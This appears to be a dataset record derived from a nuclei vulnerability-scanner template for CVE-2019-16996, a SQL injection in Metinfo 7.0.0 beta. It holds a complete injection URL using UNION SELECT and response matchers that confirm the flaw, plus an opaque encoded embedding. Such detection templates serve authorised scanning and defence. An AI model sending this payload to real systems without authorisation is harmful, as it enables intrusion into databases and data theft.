# Slot: bad9fd0cc78a7bad
## Domain
security/nuclei/high

## Invariant
Metinfo 7.0.0 beta - SQL Injection

## Context
tags: cve2019, cve, metinfo, sqli, vkev, vuln
cwe: CWE-89
provenance: nuclei-templates/http/cves/2019/CVE-2019-16996.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/admin/?n=product&c=product_admin&a=dopara&app_type=shop&id=1%20union%20SELECT%201,2,3,25367*75643,5,6,7%20limit%205,1%20%23']

## Gate
- word part=body values=['1918835981'] cond=or
- status part=body values=[200] cond=or

## Embedding
5+L5/hn9Cfv1+QL2FAv7/vn4DfILBwbo8g8DAPzKC/j+9gH8/f77DgYH5w378fv+DQn+8vAQDOkOAf8JDwvJG+4WB+f5BP0B/RcPAQD2B/0BBwft/f7/ECUC/PMc+fAMDvDuf+0S4gMOBQXSEf8C/Rvr++8N++/9BO4CDBYRDh36CAgG6/0GBfv7CvLu8ADz7CjqEubr+hvhDucVFgrtDO/t7CT/1OwS/Qr/9v/q/QEDBP8TAQTzFwb78f0OBOz09AUM+wECAfEwA+8P8vPz3w78/BgSCOEC6wcKAvQU7ocL+PDa+fkB+xgHKADWAP4V7/P+AO7r7hEIKQcA6xcXCesX8/4c+AX68fznH+4C7xMN+hkJGg3/6/kGCCT68PwE/BbkHvnfLuz2Dgf2/wMH/v0EA/cwBRci7/H8++oR+aIIHQ0K9Rja2+3/CvMEBw8c7wr39wguI+4SBhIHFuwAEggdDvkD9vjuI/YS/t4I+Q/+BA4FDBIEGfz8BBD4AB7o

## Metadata
- source: marked
- severity: high
